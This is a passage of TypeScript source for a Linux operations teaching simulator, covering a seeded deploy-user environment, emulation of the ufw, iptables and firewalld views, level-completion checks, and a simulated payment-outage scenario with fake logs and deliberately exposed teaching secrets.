       （同一棵树、同一套用户和权限、同一个内核规则表）—— 学生照样能 ls / cat /
       tail / grep / ss，先看清现场再动手。不一样的只有两件事：
       1) 登录账号是 deploy（uid 1001，在 sudo 和 www-data 组里，这才是运维账号）；
       2) 机器上跑的是「发布出去的应用」，nginx 不是默认站点，得自己配。 */
    state.linuxFs = buildInitialTree();
    // 真机装完 nginx 都会先把默认站点摘掉，否则谁都在 80 上抢：这一步替学生做了
    deleteNode(state.linuxFs, "/etc/nginx/sites-enabled/default");
    makeDirs(state.linuxFs, "/home/deploy", "deploy", "deploy", 0o755);
    makeDirs(state.linuxFs, "/srv", "root", "root", 0o755);
    makeDirs(state.linuxFs, "/etc/nginx/conf.d", "root", "root", 0o755);
    makeDirs(state.linuxFs, "/etc/nginx/sites-enabled", "root", "root", 0o755);
    makeDirs(state.linuxFs, "/etc/systemd/system", "root", "root", 0o755);
    makeDirs(state.linuxFs, "/var/www", "root", "root", 0o755);
    makeDirs(state.linuxFs, "/var/log/apps", "deploy", "deploy", 0o755);
    makeFile(state.linuxFs, "/home/deploy/.profile", "export PATH=$PATH:/usr/local/go/bin\nexport EDITOR=vim\n", "deploy", "deploy", 0o644);
    /* nginx 的主配置：装完包就是这个样子（Ubuntu 的 /etc/nginx/nginx.conf 精简版）。
       关键在最后两行 include —— 学生写的 /etc/nginx/conf.d/xxx.conf 就是靠它被读进去的，
       少了这两行，`cat nginx.conf` 会和「我写的配置为什么生效了」对不上。
       基础树里那份只是个内联的默认站点，这儿整个换掉。 */
    makeFile(state.linuxFs, "/etc/nginx/nginx.conf", [
      "user www-data;",
      "worker_processes auto;",
      "pid /run/nginx.pid;",
      "",
      "events {",
      "    worker_connections 768;",
      "}",
      "",
      "http {",
      "    include /etc/nginx/mime.types;",
      "    default_type application/octet-stream;",
      "",
      "    access_log /var/log/nginx/access.log;",
      "    error_log /var/log/nginx/error.log;",
      "    sendfile on;",
      "    keepalive_timeout 65;",
      "    gzip on;",
      "",
      "    include /etc/nginx/conf.d/*.conf;",
      "    include /etc/nginx/sites-enabled/*;",
      "}",
    ].join("\n") + "\n", "root", "root", 0o644);
    state.users = {
      ...DEFAULT_USERS,
      deploy: { name: "deploy", uid: 1001, groups: ["deploy", "sudo", "www-data"], home: "/home/deploy", shell: "/bin/bash", password: TEACHING_PASSWORD },
    };
    state.groups = {
      ...DEFAULT_GROUPS,
      sudo: { ...DEFAULT_GROUPS.sudo, members: ["student", "deploy"] },
      deploy: { name: "deploy", gid: 1001, members: ["deploy"] },
      "www-data": { ...DEFAULT_GROUPS["www-data"], members: ["deploy"] },
    };
    state.currentUser = "deploy";
    state.originalUser = "deploy";
    state.suStack = [];
    state.pendingAuth = null;
    state.mounts = { ...DEFAULT_MOUNTS };
    state.devices = {};
    state.env = {
      ...DEFAULT_ENV,
      HOME: "/home/deploy", USER: "deploy", LOGNAME: "deploy", PWD: "/home/deploy",
      PATH: "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/local/go/bin",
      HOSTNAME: "ops-lab-web01", PS1: "\\u@\\h:\\w\\$ ",
      JAVA_HOME: "/usr/lib/jvm/java-17-openjdk-amd64",
      LANG: "en_US.UTF-8",
    };
    state.cwd = "/home/deploy";
    state.prevCwd = "/home/deploy";
    state.exitCode = 0;
    state.firewall = { enabled: false, defaultIncoming: "allow", defaultOutgoing: "allow", rules: [] };
    // 只有 sshd 在听。nginx 和各个应用都要靠学生自己起来 —— 端口表是「谁在听」的事实，
    // 不能提前替它们摆好，否则 ss 就是在骗人
    state.listeners = [{ proto: "tcp", bind: "0.0.0.0", port: 22, process: "sshd", pid: 567, fd: 3 }];
    state.services = { nginx: "Stopped", sshd: "Running" };
    state.deployApps = {};
    state.deploySites = [];
    state.deployNginxTest = null;
  }
  return state;
}

// ─── Helpers ─────────────────────────────────────────────────

function result(state: ShellState, lines: ShellLine[], effect: string, focus: string, action: string): CommandResult {
  return { lines, effect, focus, action, state };
}
const ok = (text: string): ShellLine => ({ text, tone: "success" });
const info = (text: string): ShellLine => ({ text, tone: "info" });
const warn = (text: string): ShellLine => ({ text, tone: "warn" });
const err = (text: string): ShellLine => ({ text, tone: "error" });
/** 命令没失败，只是输出内容里带着 error/冲突字样（grep 命中的日志行） */
const alert = (text: string): ShellLine => ({ text, tone: "alert" });

// ─── Linux: 统一权限提示语 ────────────────────────────────────

/** 所有命令共用同一套报错，学生看到的关键词永远是 Permission denied */
function linuxError(cmd: string, label: string, code: "missing" | "denied" | "notdir" | "notfile"): ShellLine {
  const tail =
    code === "missing" ? "No such file or directory"
      : code === "denied" ? "Permission denied"
        : code === "notdir" ? "Not a directory"
          : "Is a directory";
  return { text: `${cmd}: ${label}: ${tail}`, tone: "error" };
}

/** 非 root 执行管理命令时的拒绝语：按真机（util-linux / systemd）的原话回，英文 */
function rootRequired(cmd: string, detail?: string): ShellLine {
  const text =
    cmd === "reboot" || cmd === "poweroff" || cmd === "shutdown"
      ? `${cmd}: Need to be root`
      : cmd === "systemctl" && detail
        ? `Failed to ${detail.replace(/^systemctl\s+/, "")}: Access denied`
        : cmd === "mount"
          ? "mount: only root can do that"
          : cmd === "umount"
            ? `umount: ${(detail || "").replace(/^umount\s+/, "")}: must be superuser to unmount`
            : `${cmd}: Permission denied`;
  return { text, tone: "error" };
}

/** 页面上要明确告诉学生：这个密码是离线模拟的，不是真实系统密码 */
export const OFFLINE_PASSWORD_NOTE = `🔒 离线模拟密码：${TEACHING_PASSWORD}（本页面专用的教学密码，不是真实系统密码）`;

/** 各个块设备的容量信息，mount / df / lsblk 共用一份 */
export const DEVICE_META: Record<string, { fs: string; size: string; used: string; avail: string; usePercent: string; label: string }> = {
  "/dev/sda1": { fs: "ext4", size: "50G", used: "12G", avail: "35G", usePercent: "26%", label: "系统盘分区" },
  "/dev/sda2": { fs: "ext4", size: "450G", used: "60G", avail: "368G", usePercent: "15%", label: "系统第二分区" },
  "/dev/sdb1": { fs: "ext4", size: "100G", used: "85G", avail: "10G", usePercent: "90%", label: "数据盘分区" },
  "/dev/sdc1": { fs: "vfat", size: "16G", used: "5G", avail: "11G", usePercent: "31%", label: "U 盘（FAT32）" },
  // 业务数据盘（第 37/39 关的 /srv 挂在这上面）和一块待用的 500G SSD
  "/dev/sdd1": { fs: "ext4", size: "200G", used: "144G", avail: "56G", usePercent: "72%", label: "业务数据盘" },
  "/dev/sde1": { fs: "ext4", size: "500G", used: "4.2G", avail: "496G", usePercent: "1%", label: "备用 SSD" },
};

/* ─── Linux: 防火墙引擎 ──────────────────────────────────────
   三个「门面」读写同一份 state.firewall.rules，因为真机上内核里只有一张 netfilter 表：
     · ufw status          —— 只看 origin === "ufw" 的规则（自己的 /etc/ufw 配置）
     · iptables -L         —— 全都看得见，这才是内核里真正生效的东西
     · firewall-cmd        —— 只看 origin === "firewalld" 的规则，还分运行时区和永久区
   这条「视角差」就是第 42 关的核心：ufw 里干干净净，iptables 里躺着一条误封的 DROP。

   三家的持久化语义也如实分开（这才是最容易被忽略的知识点）：
     · ufw        allow 一条 = 立刻生效 + 写进 /etc/ufw（重启还在），所以 runtime/permanent 都置位
     · iptables   -A 只改内存里的表，reboot 就没了 —— 必须 iptables-save 存成文件才算落盘
     · firewalld  --add-port 只进运行时区，reload 就丢；要 --permanent + --reload 才落盘 */

/** ufw / firewall-cmd 接受服务名（真机上是查 /etc/services），这里只收教学用得上的 */
const FIREWALL_SERVICES: Record<string, { port: string; proto: "tcp" | "udp" }> = {
  ssh: { port: "22", proto: "tcp" },
  http: { port: "80", proto: "tcp" },
  https: { port: "443", proto: "tcp" },
  smtp: { port: "25", proto: "tcp" },
  domain: { port: "53", proto: "tcp" },
  mysql: { port: "3306", proto: "tcp" },
  postgresql: { port: "5432", proto: "tcp" },
  redis: { port: "6379", proto: "tcp" },
  vnc: { port: "5900", proto: "tcp" },
  "dhcpv6-client": { port: "546", proto: "udp" },
};

/** 端口倒查服务名：iptables 不带 -n 时会把 80 显示成 http */
function serviceNameOfPort(port: string, proto: "tcp" | "udp" | "any"): string | null {
  for (const [name, spec] of Object.entries(FIREWALL_SERVICES)) {
    if (spec.port === port && (proto === "any" || spec.proto === proto)) return name;
  }
  return null;
}

/** 拿防火墙状态（老存档里没这个字段，第一次用到时补上） */
function fw(state: ShellState): FirewallState {
  if (!state.firewall) {
    state.firewall = { enabled: false, defaultIncoming: "allow", defaultOutgoing: "allow", rules: [] };
  }
  return state.firewall;
}

/** "22" / "22/tcp" / "ssh" → 端口规格；不像端口就返回 null */
function parsePortSpec(raw: string): { port: string; proto: "tcp" | "udp" | "any"; service?: string } | null {
  const text = raw.trim().toLowerCase().replace(/^port\s+/, "");
  if (!text) return null;
  const service = FIREWALL_SERVICES[text];
  if (service) return { port: service.port, proto: service.proto, service: text };
  const [bare, protoText = ""] = text.split("/");
  if (!/^\d+$/.test(bare)) return null;
  const proto = protoText === "tcp" || protoText === "udp" ? protoText : "any";
  return { port: bare, proto };
}

/** "203.0.113.7" / "192.168.1.0/24" / "any" → 归一化的来源；不像来源就返回 null */
function parseFromSpec(raw: string): string | null {
  const text = raw.trim().toLowerCase();
  if (!text || text === "any" || text === "anywhere" || text === "0.0.0.0/0") return "Anywhere";
  if (/^\d{1,3}(\.\d{1,3}){3}(\/\d{1,2})?$/.test(text)) return text;
  return null;
}

/** 规则的来源归一化：学生写 from any / from 0.0.0.0/0 都当成 Anywhere */
function normalizeFrom(raw: string): string | null {
  return parseFromSpec(raw);
}

/** 端口是否命中（学生写 allow 22 不带协议时也认，等于放行得更宽） */
function portSpecMatches(rule: FirewallRule, spec: { port: string; proto: "tcp" | "udp" | "any" }): boolean {
  if (rule.port !== spec.port) return false;
  return spec.proto === "any" || rule.proto === "any" || rule.proto === spec.proto;
}

/** ufw / firewall-cmd 的端口显示：22（any）/ 22/tcp */
function portDisplay(port: string, proto: FirewallRule["proto"]): string {
  return proto === "any" ? port : `${port}/${proto}`;
}

/** 加规则（同一套规则重复加不会堆两条，真机也是这个行为） */
function fwAddRule(state: ShellState, rule: FirewallRule) {
  const table = fw(state);
  const dup = table.rules.find(
    (r) => r.origin === rule.origin && r.action === rule.action && r.port === rule.port
      && r.from === rule.from && r.service === rule.service,
  );
  if (dup) {
    dup.runtime = dup.runtime || rule.runtime;
    dup.permanent = dup.permanent || rule.permanent;
    return dup;
  }
  table.rules.push(rule);
  return rule;
}

/** 删规则：按「谁加的 + 动作 + 端口/来源」定位，返回是否删掉了 */
function fwDeleteRule(state: ShellState, want: {
  /** 不给 origin 就是谁都删（iptables -D 能看到整张内核表） */
  origin?: FirewallRule["origin"];
  action: FirewallRule["action"];
  port?: string;
  proto?: "tcp" | "udp" | "any";
  from?: string;
  /** 只在内核里正在生效的规则里找（iptables 的视角） */
  runtimeOnly?: boolean;
}): boolean {
  const table = fw(state);
  const idx = table.rules.findIndex((r) => {
    if (want.origin && r.origin !== want.origin) return false;
    if (want.runtimeOnly && !r.runtime) return false;
    if (r.action !== want.action) return false;
    if (want.port != null && (r.port !== want.port || !portSpecMatches(r, { port: want.port, proto: want.proto ?? "any" }))) return false;
    if (want.from != null && r.from !== want.from) return false;
    return true;
  });
  if (idx < 0) return false;
  table.rules.splice(idx, 1);
  return true;
}

/** 解析 iptables 的规则参数（-A / -I / -D 共用）：-s / -p / --dport / -j */
function parseIptablesSpec(args: string[]): {
  chain: string;
  action: FirewallRule["action"] | null;
  from: string;
  port: string;
  proto: "tcp" | "udp" | "any";
  /** 光秃秃的数字（iptables -D INPUT 1 里的行号） */
  bareNumber: number | null;
} {
  const out = {
    chain: "INPUT",
    action: null as FirewallRule["action"] | null,
    from: "Anywhere",
    port: "",
    proto: "any" as "tcp" | "udp" | "any",
    bareNumber: null as number | null,
  };
  // 这些选项后面跟着一个取值，取值不能被当成行号
  const valueFlags = new Set([
    "-s", "--source", "-d", "--destination", "-p", "--protocol", "--dport", "--destination-port",
    "-j", "--jump", "-m", "--match", "-i", "--in-interface", "-o", "--out-interface",
    "-t", "--table", "-w", "--wait", "--sport", "--source-port",
  ]);
  for (let i = 0; i < args.length; i += 1) {
    const a = args[i];
    const val = args[i + 1];
    if (/^-/.test(a)) {
      if (valueFlags.has(a) && val != null) {
        if (a === "-s" || a === "--source") {
          const from = normalizeFrom(val);
          if (from != null) out.from = from;
        } else if (a === "-p" || a === "--protocol") {
          const proto = val.toLowerCase();
          if (proto === "tcp" || proto === "udp") out.proto = proto;
        } else if (a === "--dport" || a === "--destination-port") {
          const spec = parsePortSpec(val);
          if (spec) {
            out.port = spec.port;
            if (out.proto === "any" && spec.proto !== "any") out.proto = spec.proto;
          }
        } else if (a === "-j" || a === "--jump") {
          out.action = /DROP|REJECT/i.test(val) ? "DENY" : /ACCEPT/i.test(val) ? "ALLOW" : null;
        }
        i += 1;
      }
      continue;
    }
    if (/^(INPUT|OUTPUT|FORWARD)$/.test(a)) {
      out.chain = a;
      continue;
    }
    if (/^\d+$/.test(a) && out.bareNumber == null) out.bareNumber = Number(a);
  }
  return out;
}

/** 内核里真正生效的规则（iptables -L 看到的；按加入顺序排） */
function liveRules(state: ShellState): FirewallRule[] {
  return fw(state).rules.filter((r) => r.runtime);
}

/** iptables -S / iptables-save 的规则行（同一份内核表，两种打印格式共用这段） */
function iptablesSpecLines(state: ShellState): string[] {
  return liveRules(state).map((r) => {
    const parts = ["-A INPUT"];
    if (r.from !== "Anywhere") parts.push(`-s ${r.from}`);
    if (r.port) {
      const proto = r.proto === "any" ? "tcp" : r.proto;
      parts.push(`-p ${proto}`, `-m ${proto}`, `--dport ${r.port}`);
    }
    parts.push(`-j ${r.action === "ALLOW" ? "ACCEPT" : "DROP"}`);
    return parts.join(" ");
  });
}

/** 链的默认策略：INPUT/OUTPUT 跟着 ufw 的默认策略走，FORWARD 这台机器上一直放行 */
function iptablesPolicy(state: ShellState, chain: string): string {
  const f = fw(state);
  if (chain === "INPUT") return f.defaultIncoming === "deny" ? "DROP" : "ACCEPT";
  if (chain === "OUTPUT") return f.defaultOutgoing === "deny" ? "DROP" : "ACCEPT";
  return "ACCEPT";
}

/** iptables -L 的表头列宽（照抄真机的排版，学生拿眼对齐列名） */
const IPTABLES_HEAD = "target     prot opt source               destination         ";

/** iptables -L [-n] [--line-numbers]：把内核表按真机的列宽打印出来 */
function renderIptables(state: ShellState, opts: { numeric: boolean; lineNumbers: boolean; chain: string }): string[] {
  const rows = opts.chain === "INPUT" ? liveRules(state) : [];
  const out = [`Chain ${opts.chain} (policy ${iptablesPolicy(state, opts.chain)})`];
  out.push(opts.lineNumbers ? `num  ${IPTABLES_HEAD}` : IPTABLES_HEAD);
  rows.forEach((r, i) => {
    const source = r.from === "Anywhere" ? (opts.numeric ? "0.0.0.0/0" : "anywhere") : r.from;
    const dest = opts.numeric ? "0.0.0.0/0" : "anywhere";
    let extra = "";
    if (r.port) {
      const proto = r.proto === "any" ? "tcp" : r.proto;
      // 不带 -n 时 iptables 会把端口反查成服务名（80 → http）
      const shown = opts.numeric ? r.port : serviceNameOfPort(r.port, proto) || r.port;
      extra = `${proto} dpt:${shown}`;
      if (r.origin === "ufw") extra += ` /* ufw: ${r.action === "ALLOW" ? "allow" : "deny"} ${portDisplay(r.port, r.proto)} */`;
    }
    const line = `${(r.action === "ALLOW" ? "ACCEPT" : "DROP").padEnd(11)}${(r.port ? (r.proto === "any" ? "tcp" : r.proto) : "all").padEnd(5)}--  ${source.padEnd(21)}${dest.padEnd(21)}${extra}`.trimEnd();
    out.push(opts.lineNumbers ? `${String(i + 1).padEnd(5)}${line}` : line);
  });
  return out;
}

/** iptables-save 的时间戳格式：Thu Sep 11 02:14:33 2026 */
function iptablesTimestamp(): string {
  const d = new Date();
  const days = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
  const months = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  const p = (n: number) => String(n).padStart(2, "0");
  return `${days[d.getDay()]} ${months[d.getMonth()]} ${String(d.getDate()).padStart(2, " ")} ${p(d.getHours())}:${p(d.getMinutes())}:${p(d.getSeconds())} ${d.getFullYear()}`;
}

/** iptables-save：真机把这个输出重定向到文件才算把规则存下来 */
function iptablesSaveLines(state: ShellState): string[] {
  return [
    `# Generated by iptables-save v1.8.7 on ${iptablesTimestamp()}`,
    "*filter",
    `:INPUT ${iptablesPolicy(state, "INPUT")} [0:0]`,
    ":FORWARD ACCEPT [0:0]",
    `:OUTPUT ${iptablesPolicy(state, "OUTPUT")} [0:0]`,
    ...iptablesSpecLines(state),
    "COMMIT",
    `# Completed on ${iptablesTimestamp()}`,
  ];
}

/** firewalld 的端口清单（运行时区 / 永久区两套） */
function firewalldPorts(state: ShellState, permanent: boolean): string[] {
  return fw(state).rules
    .filter((r) => r.origin === "firewalld" && !r.service && r.port && (permanent ? r.permanent : r.runtime))
    .map((r) => portDisplay(r.port, r.proto));
}

/** firewalld 的服务清单（--add-service=http 那种） */
function firewalldServices(state: ShellState, permanent: boolean): string[] {
  return fw(state).rules
    .filter((r) => r.origin === "firewalld" && r.service && (permanent ? r.permanent : r.runtime))
    .map((r) => r.service as string);
}

/** firewall-cmd --list-all 的 public 区（真机输出就是这个样子） */
function renderFirewalldZone(state: ShellState): string[] {
  const enabled = fw(state).enabled;
  return [
    `public (${enabled ? "active" : "inactive"})`,
    "  target: default",
    "  icmp-block-inversion: no",
    "  interfaces: eth0",
    "  sources: ",
    `  services: ${firewalldServices(state, false).join(" ")}`,
    `  ports: ${firewalldPorts(state, false).join(" ")}`,
    "  protocols: ",
    "  masquerade: no",
    "  forward-ports: ",
    "  source-ports: ",
    "  icmp-blocks: ",
    "  rich rules: ",
  ];
}

/** reload：丢掉所有「没写进永久配置」的运行时规则（firewalld 那个经典坑就在这） */
function firewalldReload(state: ShellState) {
  const table = fw(state);
  table.rules = table.rules.filter((r) => r.origin !== "firewalld" || r.permanent);
  for (const r of table.rules) {
    if (r.origin === "firewalld") r.runtime = true;
  }
}

/** ufw 的规则清单（status / status verbose / status numbered 共用） */
function ufwRows(state: ShellState): { to: string; action: string; from: string }[] {
  return fw(state).rules
    .filter((r) => r.origin === "ufw" && r.runtime)
    .map((r) => ({
      to: r.port ? portDisplay(r.port, r.proto) : "Anywhere",
      action: r.action === "ALLOW" ? "ALLOW IN" : "DENY IN",
      from: r.from,
    }));
}

/**
 * ufw status [verbose|numbered] 的输出。
 * 真机上 ufw 关着的时候只打一行 Status: inactive，规则表根本不显示 ——
 * 所以「ufw 没开 = 规则写了也没生效」这件事在这里是看得见的。
 */
function renderUfwStatus(state: ShellState, opts: { verbose: boolean; numbered: boolean }): string[] {
  const f = fw(state);
  if (!f.enabled) return ["Status: inactive"];
  const out = ["Status: active"];
  if (opts.verbose) {
    out.push("Logging: on (low)");
    out.push(`Default: ${f.defaultIncoming} (incoming), ${f.defaultOutgoing} (outgoing), disabled (routed)`);
    out.push("New profiles: skip");
  }
  const rows = ufwRows(state);
  if (rows.length) {
    const header = opts.numbered ? "     To                         Action      From" : "To                         Action      From";
    const underline = opts.numbered ? "     --                         ------      ----" : "--                         ------      ----";
    out.push("", header, underline);
    rows.forEach((row, i) => {
      const prefix = opts.numbered ? `[${String(i + 1).padStart(2)}] ` : "";
      // 简版 status 不写 IN/OUT，verbose 和 numbered 才写 —— 和真机一致
      const action = opts.verbose || opts.numbered ? row.action : row.action.replace(" IN", "");
      out.push(`${prefix}${row.to.padEnd(27)}${action.padEnd(12)}${row.from}`);
    });
  }
  return out;
}

/**
 * 防火墙结果断言：默认看「规则表里有没有这条规则」，写了 permanent: true 才额外要求
 * 它已经落进永久配置。这样学生用 ufw / firewalld / iptables 哪一套写法都能过关。
 */
export type FirewallOutcome = {
  kind: "firewall";
  enabled?: boolean;                    // 防火墙开关
  defaultIncoming?: "allow" | "deny";    // 默认入站策略
  allow?: string[];                      // 必须放行的端口（"22" / "22/tcp" / "ssh"）
  deny?: string[];                       // 必须拒绝的端口或来源 IP
  allowFrom?: string[];                  // 必须放行的来源网段
  absent?: string[];                     // 这些端口/来源上不能再有任何规则（删掉了）
  permanent?: boolean;                   // 上面命中的规则还必须写进了永久配置
  runtimeOnly?: string[];                // 这些端口只在运行时区、还没落盘（firewalld 的坑）
};

export function firewallOutcomeSatisfied(state: ShellState, o: FirewallOutcome): boolean {
  const f = fw(state);
  // 要 permanent 的断言，必须「现在生效 + 重启后还在」两个都满足：
  // firewalld 上只写 --permanent 不 reload 是半成品，运行时区里其实还没有这条规则
  const rules = o.permanent === true ? f.rules.filter((r) => r.permanent && r.runtime) : f.rules;
  if (o.enabled != null && f.enabled !== o.enabled) return false;
  if (o.defaultIncoming != null && f.defaultIncoming !== o.defaultIncoming) return false;

  const hasPortRule = (specText: string, action: FirewallRule["action"]): boolean => {
    const spec = parsePortSpec(specText);
    if (!spec) return false;
    return rules.some((r) => r.action === action && r.from === "Anywhere" && portSpecMatches(r, spec));
  };
  const hasFromRule = (specText: string, action: FirewallRule["action"]): boolean => {
    const from = parseFromSpec(specText);
    if (!from) return false;
    return rules.some((r) => r.action === action && r.from === from);
  };
  /** 这个端口 / 来源在规则表里还提到过吗（用来判「删干净了没有」） */
  const referenced = (specText: string): boolean => {
    const spec = parsePortSpec(specText);
    if (spec) return f.rules.some((r) => r.port === spec.port);
    const from = parseFromSpec(specText);
    if (from) return f.rules.some((r) => r.from === from);
    return false;
  };

  if (o.allow?.some((s) => !hasPortRule(s, "ALLOW"))) return false;
  if (o.deny?.some((s) => !(hasPortRule(s, "DENY") || hasFromRule(s, "DENY")))) return false;
  if (o.allowFrom?.some((s) => !hasFromRule(s, "ALLOW"))) return false;
  if (o.absent?.some(referenced)) return false;
  if (o.runtimeOnly?.some((s) => {
    const spec = parsePortSpec(s);
    if (!spec) return false;
    return !f.rules.some((r) => r.runtime && !r.permanent && portSpecMatches(r, spec));
  })) return false;
  return true;
}

/** ss / netstat 的监听表：每台机器开着的服务不一样，所以跟着关卡种子走 */
function ssLine(entry: ListenerEntry): string {
  const addr = `${entry.bind}:${entry.port}`;
  const state = entry.proto === "tcp" ? "LISTEN" : "UNCONN";
  const users = `users:(("${entry.process}",pid=${entry.pid},fd=${entry.fd}))`;
  return `${entry.proto.padEnd(6)}${state.padEnd(7)}${addr.padEnd(20)}0.0.0.0:*${"".padEnd(10)}${users}`;
}

function renderSs(state: ShellState): string {
  const entries = state.listeners || defaultListeners();
  return ["Netid State  Local Address:Port  Peer Address:Port  Process", ...entries.map(ssLine)].join("\n");
}

/** 公共教学机的监听表（和升级前那三行硬编码一模一样，老关卡的断言不受影响） */
function defaultListeners(): ListenerEntry[] {
  return [
    { proto: "tcp", bind: "0.0.0.0", port: 22, process: "sshd", pid: 567, fd: 3 },
    { proto: "tcp", bind: "0.0.0.0", port: 80, process: "nginx", pid: 901, fd: 6 },
    { proto: "tcp", bind: "127.0.0.1", port: 5432, process: "postgres", pid: 1024, fd: 5 },
  ];
}

/** 挂载表变了以后，把 /proc/mounts 的内容同步成最新的（真机上它就是内核给的挂载表） */
function syncMountsFile(state: ShellState) {
  if (!state.linuxFs) return;
  const proc = getNode(state.linuxFs, "/proc/mounts");
  if (!proc || proc.type !== "file") return;
  const rows = [
    "rootfs / rootfs rw 0 0",
    ...Object.entries(state.mounts || {}).map(
      ([mp, m]) => `${m.device} ${mp} ${m.fs} rw,relatime 0 0`,
    ),
    "tmpfs /dev/shm tmpfs rw,nosuid,nodev 0 0",
    "proc /proc proc rw,nosuid,nodev,noexec,relatime 0 0",
  ];
  proc.content = rows.join("\n");
  proc.size = proc.content.length;
  proc.modified = new Date();
}

/** $VAR / ${VAR} 展开；未定义的变量原样保留，学生看得见自己写错了什么 */function expandVars(token: string, env: Record<string, string>, home: string): string {
  let out = token;
  if (out === "~") return home;
  if (out.startsWith("~/")) out = home + out.slice(1);
  if (!out.includes("$")) return out;
  return out.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)/g, (whole, braced, bare) => {
    const name = braced || bare;
    return Object.prototype.hasOwnProperty.call(env, name) ? env[name] : whole;
  });
}

/** cd / su / exit 之后同步 PWD、OLDPWD，让 echo $PWD 跟真机一致 */
function syncPwd(state: ShellState, previousCwd?: string) {
  if (!state.env) state.env = { ...DEFAULT_ENV };
  if (previousCwd && previousCwd !== state.cwd) state.env.OLDPWD = previousCwd;
  state.env.PWD = state.cwd;
}

/** 切换用户后刷新 shell 环境（HOME / USER / LOGNAME / SHELL） */
function syncUserEnv(state: ShellState, login: boolean) {
  const u = state.users?.[state.currentUser || "student"] || DEFAULT_USERS.student;
  if (!state.env) state.env = { ...DEFAULT_ENV };
  state.env.USER = u.name;
  state.env.LOGNAME = u.name;
  state.env.SHELL = u.shell;
  // 只有登录式切换（su -）才会把 HOME 和所在目录一起切过去；
  // 普通 su 只换身份 —— 真机上 $HOME 还是原来那个，这是个经典坑。
  if (login) {
    state.env.HOME = u.home;
    state.cwd = u.home;
    state.prevCwd = u.home;
  }
  syncPwd(state);
}

export { expandVars as expandLinuxVars };

// ═══════════════════════════════════════════════════════════════
//  关卡开场世界（Level Seeds）
//  第 1-36 关共用同一台教学机；37 关往后每一道大题都是「另一家公司、
//  另一台机器」，必须有自己的现场：自己的业务目录、自己的挂载表、
//  自己的入侵痕迹。种子只在登记的关卡生效，其它关卡一行都不受影响。
// ═══════════════════════════════════════════════════════════════

const MB = 1024 * 1024;
const GB = 1024 * MB;

type LevelSeed = (state: ShellState) => void;

/** 在树里写一份文件（覆盖同名文件；不查权限 —— 这是上帝视角，种的是机器出厂状态） */
function seedFile(root: FsNode, path: string, content: string, mode = 0o644, owner = "root", group = "root") {
  const f = makeFile(root, path, content, owner, group, mode);
  if (f) f.size = content.length;
  return f;
}

/** 大文件：内容只给一小段预览，体积按真实值算 —— 终端不会被刷爆 */
function seedBigFile(root: FsNode, path: string, preview: string, bytes: number, mode = 0o640, owner = "root", group = "root") {
  const f = seedFile(root, path, preview, mode, owner, group);
  if (f) f.size = bytes;
  return f;
}

const seedDir = (root: FsNode, path: string, owner = "root", group = "root") =>
  makeDirs(root, path, owner, group, 0o755);

/** 挂上一块盘，并把 /proc/mounts 一起同步（真机上挂载表就是内核给的） */
function seedMount(state: ShellState, mountPoint: string, device: string, meta: { fs?: string; size: string; used: string; avail: string; usePercent: string }) {
  state.mounts = {
    ...(state.mounts || DEFAULT_MOUNTS),
    [mountPoint]: {
      device,
      fs: meta.fs || "ext4",
      size: meta.size,
      used: meta.used,
      avail: meta.avail,
      usePercent: meta.usePercent,
      mountPoint,
    },
  };
  syncMountsFile(state);
}

/** 第 37 关：大促零点，支付链路雪崩（业务盘被 3.4G trace 写满 + nginx 挂了 + 密钥权限过松） */
function seedPaymentOutage(state: ShellState) {
  const root = state.linuxFs!;
  seedDir(root, "/srv/payment");
  // 业务盘：200G 只剩 2G
  seedMount(state, "/srv", "/dev/sdd1", { size: "200G", used: "196G", avail: "2.0G", usePercent: "98%" });

  seedFile(root, "/srv/payment/VERSION", "4.2.1\n");
  seedFile(root, "/srv/payment/config.yml", [
    "service: payment-api",
    "env: production",
    "listen: 8080",
    "db:",
    "  host: db-primary.internal",
    "  pool:",
    "    min: 2",
    "    max: 5          # flash sale needs 50 -- see postmortem 2026-09-11",
    "trace:",
    "  enabled: true",
    "  path: /srv/payment/trace.log",
    "",
  ].join("\n"));
  // 生产密钥，权限却是 644（人人可读）—— 第十步就是把它锁上
  seedFile(root, "/srv/payment/.env", [
    "# payment-api runtime secrets -- rotate after every incident",
    "DB_PASSWORD=Pr0d-Pay-9f3a21",
    "REDIS_PASSWORD=r3d1s-0b7c44",
    "SIGN_KEY=pay-sign-77c1e9",
    "",
  ].join("\n"));
  seedFile(root, "/srv/payment/app.log", [
    "2026-09-11 00:04:58 INFO  payment-api booting, version 4.2.1",
    "2026-09-11 00:04:59 INFO  config loaded from /srv/payment/config.yml",
    "2026-09-11 00:05:00 INFO  db pool created: min=2 max=5",
    "2026-09-11 00:05:41 WARN  gateway latency p99 = 812ms",
    "2026-09-11 00:06:02 WARN  db pool active=5 idle=0 waiting=12",
    "2026-09-11 00:06:11 WARN  db pool active=5 idle=0 waiting=37",
    "2026-09-11 00:06:12 ERROR db pool exhausted: no connection within 3000ms",
    "2026-09-11 00:06:12 ERROR order 88213001 charge failed: DB timeout",
    "2026-09-11 00:06:13 ERROR order 88213002 charge failed: DB timeout",
    "2026-09-11 00:06:20 ERROR trace dump written to /srv/payment/trace.log (3.4G)",
    "2026-09-11 00:06:44 ERROR order 88213090 charge failed: DB timeout",
    "2026-09-11 00:07:03 ERROR disk write failed: No space left on device",
    "2026-09-11 00:07:04 FATAL shutting down: cannot write trace file",
    "",
  ].join("\n"));
  seedFile(root, "/srv/payment/gateway.log", [
    "2026-09-11T00:06:12Z gw client=10.0.4.31 upstream=payment-api status=502 latency=3001ms",
    "2026-09-11T00:06:13Z gw client=10.0.4.31 upstream=payment-api status=502 latency=3002ms",
    "2026-09-11T00:06:20Z gw client=10.0.4.88 upstream=payment-api status=502 latency=3000ms",
    "2026-09-11T00:06:44Z gw client=10.0.4.90 upstream=payment-api status=502 latency=3004ms",
    "2026-09-11T00:07:03Z gw client=10.0.4.12 upstream=payment-api status=504 latency=5001ms",
    "2026-09-11T00:07:04Z gw client=10.0.4.12 upstream=payment-api status=504 latency=5002ms",
    "",
  ].join("\n"));
  seedBigFile(root, "/srv/payment/trace.log", [
    "[trace dump 3.4GB -- one line per request, written during the outage]",
    "2026-09-11 00:06:20 trace id=88213001 db.acquire 3001ms FAILED",
    "2026-09-11 00:06:20 trace id=88213002 db.acquire 3002ms FAILED",
    "[3 million more lines omitted...]",
